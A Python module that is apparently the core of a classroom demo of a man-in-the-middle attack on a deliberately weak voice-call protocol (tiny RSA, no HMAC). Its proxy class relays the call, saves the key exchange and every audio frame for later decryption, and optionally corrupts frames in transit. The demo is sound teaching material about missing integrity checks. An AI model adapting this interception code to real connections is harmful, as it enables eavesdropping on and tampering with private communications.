# mitm_core.py
# The REUSABLE heart of the man-in-the-middle attack - ADVANCED (live call) version.
#
# A call is: B -> A public key, then A -> B the RSA-locked AES key, then a STREAM of
# A -> B audio frames until A hangs up (see network.py). This file sits in the middle
# of one such call: it relays every block to the real receiver B, and RECORDS what it
# sees to the "captured" folder so the attacker can later:
#     * break the tiny RSA key with yafu (rsa_break.py)  -> recover the AES key
#     * decrypt the recorded frames (decrypt_call.py)    -> hear A's real words
#
# It can also TAMPER: flip a byte in each frame. Because this build has NO HMAC, B
# cannot tell - it just plays corrupted audio (nothing is "rejected"). That missing
# integrity check is the whole point of the demo.
#
# The SAME class is used by hacker_app.py (GUI), mitm.py (CLI) and
# demo_mitm_localhost.py (one-laptop rehearsal), so it is trusted once.
#
# It knows nothing about ARP spoofing / WinDivert - it just talks to a socket that A
# has (knowingly or not) connected to. Getting A's connection here is arp_mitm.py's job.

import os
import time
import socket

import config
from network import receive_block, send_block
from audio import save_wav

# Where captured calls are saved on disk (next to the .exe when frozen).
CAPTURE_FOLDER = os.path.join(config.BASE_DIR, "captured")


def _noop(*args, **kwargs):
    pass


def tamper(packet):
    # Flip one byte in the ciphertext (after the 16-byte IV) so the audio comes out
    # wrong. With no HMAC, B has no way to notice - it just plays the garbage.
    packet = bytearray(packet)
    if len(packet) > config.AES_BLOCK_SIZE:
        i = config.AES_BLOCK_SIZE + (len(packet) - config.AES_BLOCK_SIZE) // 2
        packet[i] = packet[i] ^ 0x01
    return bytes(packet)


class MitmProxy:
    """A transparent relay that sits between caller A and receiver B for one call.

    Callbacks (all optional) let a GUI watch without this file importing GUI code:
        on_log(text)                               - a line of progress text
        on_capture(kind, data, description,        - something was captured; kind is
                   noise_path=None)                  "pubkey" / "sealedkey" / "frame"
                                                     / "recorded"
        on_result(text, was_attack)                - kept for compatibility (unused:
                                                     the live protocol has no reply)
        get_attack_mode() -> bool                  - read once per call; True = tamper
    """

    def __init__(self, receiver_ip, forward_port=None, listen_port=None,
                 on_log=None, on_capture=None, on_result=None, get_attack_mode=None):
        self.receiver_ip = receiver_ip
        self.forward_port = forward_port if forward_port is not None else config.PORT
        self.listen_port = listen_port if listen_port is not None else config.PORT
        self.on_log = on_log or print
        self.on_capture = on_capture or _noop
        self.on_result = on_result or _noop
        self.get_attack_mode = get_attack_mode or (lambda: False)

        self._server = None
        self._running = False

    # ---- one whole call -------------------------------------------------
    def handle_one_call(self, sender_conn):
        # Read the attack flag ONCE, so flipping the GUI toggle mid-call cannot change
        # the attack half-way through.
        attack = bool(self.get_attack_mode())

        # Open our own connection onward to the REAL receiver B.
        self.on_log("Connecting onward to receiver B at " + self.receiver_ip
                    + ":" + str(self.forward_port))
        receiver_conn = socket.create_connection(
            (self.receiver_ip, self.forward_port), timeout=config.TIMEOUT_SECONDS)

        stamp = time.strftime("%H-%M-%S")
        os.makedirs(CAPTURE_FOLDER, exist_ok=True)
        try:
            # Handshake block 1:  B -> A   RSA public key. Public, so we relay it -
            # but we also SAVE it: this tiny key is what yafu will factor.
            public_key = receive_block(receiver_conn)
            send_block(sender_conn, public_key)
            pub_path = os.path.join(CAPTURE_FOLDER, stamp + "_pubkey.pem")
            with open(pub_path, "wb") as f:
                f.write(public_key)
            self.on_log("[1] Relayed + saved B's RSA public key (" + str(len(public_key)) + " bytes)")
            self.on_capture("pubkey", public_key,
                            "B's RSA public key. It is TINY (256-bit) on purpose - yafu can "
                            "factor it and hand us the private key. Saved to " + os.path.basename(pub_path))

            # Handshake block 2:  A -> B   the AES key, locked with RSA. We cannot open
            # it yet (we have no private key), but we SAVE it for after the yafu break.
            sealed_key = receive_block(sender_conn)
            send_block(receiver_conn, sealed_key)
            sealed_path = os.path.join(CAPTURE_FOLDER, stamp + "_sealedkey.bin")
            with open(sealed_path, "wb") as f:
                f.write(sealed_key)
            self.on_log("[2] Captured the RSA-locked AES key (" + str(len(sealed_key)) + " bytes)")
            self.on_capture("sealedkey", sealed_key,
                            "The AES key, sealed with RSA. Useless now - but crack the RSA key "
                            "and this unlocks the whole call. Saved to " + os.path.basename(sealed_path))

            # The live stream:  A -> B   one audio frame at a time, until A hangs up.
            # We save every ORIGINAL frame (what A really said) so we can decrypt it
            # later, even if we tamper with the copy we forward to B.
            frames_path = os.path.join(CAPTURE_FOLDER, stamp + "_frames.bin")
            frames_file = open(frames_path, "wb")
            ciphertext_accum = bytearray()     # for the "hear the static" playback
            count = 0
            self.on_log("[3] Call is live - recording frames"
                        + (" and TAMPERING each one" if attack else "") + " ...")
            try:
                while True:
                    try:
                        packet = receive_block(sender_conn)
                    except (ConnectionError, OSError):
                        break                  # A hung up

                    # Record the REAL frame: [4-byte length][packet].
                    frames_file.write(len(packet).to_bytes(4, "big"))
                    frames_file.write(packet)
                    ciphertext_accum += packet[config.AES_BLOCK_SIZE:]   # skip the IV
                    count += 1

                    # Forward to B (tampered copy if attacking).
                    out = tamper(packet) if attack else packet
                    try:
                        send_block(receiver_conn, out)
                    except (ConnectionError, OSError):
                        break                  # B hung up

                    # Show the stream growing (the GUI coalesces these into one row).
                    self.on_capture("frame", packet,
                                    "Live voice frame #" + str(count)
                                    + (" (TAMPERED before forwarding)" if attack else ""))
            finally:
                frames_file.close()

            # Save the captured ciphertext as a .wav so it can be PLAYED - it is just
            # static until the RSA key is broken.
            noise_path = os.path.join(CAPTURE_FOLDER, stamp + "_static.wav")
            try:
                save_wav(noise_path, bytes(ciphertext_accum))
            except Exception:
                noise_path = None

            self.on_log("[3] Call ended - recorded " + str(count) + " frame(s) to "
                        + os.path.basename(frames_path))
            self.on_capture("recorded", bytes(ciphertext_accum),
                            "Whole call recorded (" + str(count) + " frames). Right now it is only "
                            "static. Next: break the RSA key, then decrypt it to hear A.",
                            noise_path=noise_path)

        finally:
            receiver_conn.close()

    # ---- the accept loop -------------------------------------------------
    def serve_forever(self, on_ready=None):
        os.makedirs(CAPTURE_FOLDER, exist_ok=True)
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # A proxy benefits from quick re-binding across runs; this is the attacker,
        # not the receiver, so SO_REUSEADDR is fine here.
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server.bind(("0.0.0.0", self.listen_port))
        self._server.listen(5)
        self._running = True
        self.on_log("Proxy listening on port " + str(self.listen_port) + " ...")
        if on_ready:
            on_ready()

        while self._running:
            try:
                sender_conn, sender_address = self._server.accept()
            except OSError:
                break                          # socket was closed by stop()
            sender_conn.settimeout(config.TIMEOUT_SECONDS)
            self.on_log("Intercepted a call from " + sender_address[0])
            try:
                self.handle_one_call(sender_conn)
            except Exception as error:
                self.on_log("Error while relaying the call: " + str(error))
            finally:
                try:
                    sender_conn.close()
                except Exception:
                    pass

    def stop(self):
        self._running = False
        if self._server is not None:
            try:
                self._server.close()
            except Exception:
                pass
            self._server = None
